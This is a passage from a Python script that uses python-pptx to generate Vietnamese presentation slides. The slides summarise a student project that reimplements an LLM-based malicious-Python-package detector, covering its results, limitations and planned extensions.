         "Chỉ cần 1 API Gemini (gemini-3.5-flash-lite) kèm Auto-Retry; quét cấp File (.py) và tập Benchmark 13 mẫu.")
    ]

    t10_shape = s10.shapes.add_table(
        len(cmp_rows), 3, Inches(0.6), Inches(1.45), Inches(12.13), Inches(5.55)
    )
    t10 = t10_shape.table
    t10_widths = [Inches(2.4), Inches(4.86), Inches(4.87)]
    for i, w in enumerate(t10_widths):
        t10.columns[i].width = w

    for r_idx, row in enumerate(cmp_rows):
        for c_idx, val in enumerate(row):
            cell = t10.cell(r_idx, c_idx)
            cell.text = val
            cell.vertical_anchor = MSO_ANCHOR.MIDDLE
            p = cell.text_frame.paragraphs[0]
            p.font.name = "Segoe UI"
            if r_idx == 0:
                cell.fill.solid()
                cell.fill.fore_color.rgb = NAVY_DARK
                p.font.size = Pt(12)
                p.font.bold = True
                p.font.color.rgb = WHITE
            else:
                cell.fill.solid()
                cell.fill.fore_color.rgb = CARD_BG if r_idx % 2 == 1 else RGBColor(241, 245, 249)
                p.font.size = Pt(11.5)
                p.font.bold = (c_idx == 0)
                p.font.color.rgb = BLUE_ACCENT if c_idx == 0 else TEXT_DARK

    # =========================================================================
    # SLIDE 11: KẾT LUẬN, HẠN CHẾ & HƯỚNG PHÁT TRIỂN
    # =========================================================================
    s11 = prs.slides.add_slide(blank_layout)
    set_slide_bg(s11, BG_LIGHT)
    add_header(s11, "10. Tổng kết Đồ án, Thảo luận Hạn chế & Hướng Phát triển")

    add_card(s11, 0.6, 1.45, 5.9, 5.5, "Giá trị Đạt được của Đồ án Mini-PYGUARD", header_color=TEAL_ACCENT)
    add_bullets(s11, 0.85, 2.08, 5.4, 4.6, [
        "• Nắm vững công bố USENIX Security '26: Làm rõ nguyên nhân gây False Positive (15–30%) của các công cụ tĩnh truyền thống và giải pháp khai phá tri thức của PYGUARD.",
        "• Hoàn thiện Contribution 2: Xây dựng AST Alias-Aware Extractor + trích xuất bộ ba hành vi chuẩn (Action, Object, Intention) bằng gemini-3.5-flash-lite.",
        "• Tích hợp trọn vẹn Contribution 3: Xây dựng kho tri thức 2 tầng (patterns.json) và bộ suy luận RAG đạt độ chính xác 13/13 (0 False Positive, 0 False Negative).",
        "• Thực tiễn & Ổn định: Chứng minh tri thức hành vi chất lượng cao giúp mô hình nhẹ (Flash-Lite) đạt hiệu quả vượt trội, tích hợp cơ chế Auto-Retry chống lỗi 503."
    ], font_size=13)

    add_card(s11, 6.8, 1.45, 5.95, 5.5, "Hạn chế (Section 7 Paper) & Hướng Mở rộng", header_color=NAVY_DARK)
    add_bullets(s11, 7.05, 2.08, 5.45, 4.6, [
        "• Hạn chế theo thiết kế của PYGUARD:\n"
        "  - Chưa phát hiện tấn công Dependency Confusion (mã độc nằm ở gói phụ thuộc bên ngoài thay vì gói đang xét).\n"
        "  - Chưa quét các payload nhị phân hoặc tệp không phải Python nhúng trong gói.",
        "• Hướng mở rộng tiếp theo cho Đồ án:\n"
        "  - Cài đặt thuật toán PrefixSpan (Algorithm 1) để tự động khai phá chuỗi con trên tập dữ liệu hàng nghìn gói.\n"
        "  - Tích hợp FAISS Vector Store với Text Embedding để tìm kiếm Top-K tự động khi quy mô tri thức mở rộng.\n"
        "  - Mở rộng quét cấp Package (setup.py, README.md) và sang hệ sinh thái JavaScript/NPM."
    ], font_size=13)

    output_path = "Mini_PYGUARD_Presentation.pptx"
    prs.save(output_path)
    print(f"[SUCCESS] Đã ghi đè thành công file slide mới: {output_path} (11 slides)")


if __name__ == "__main__":
    create_presentation()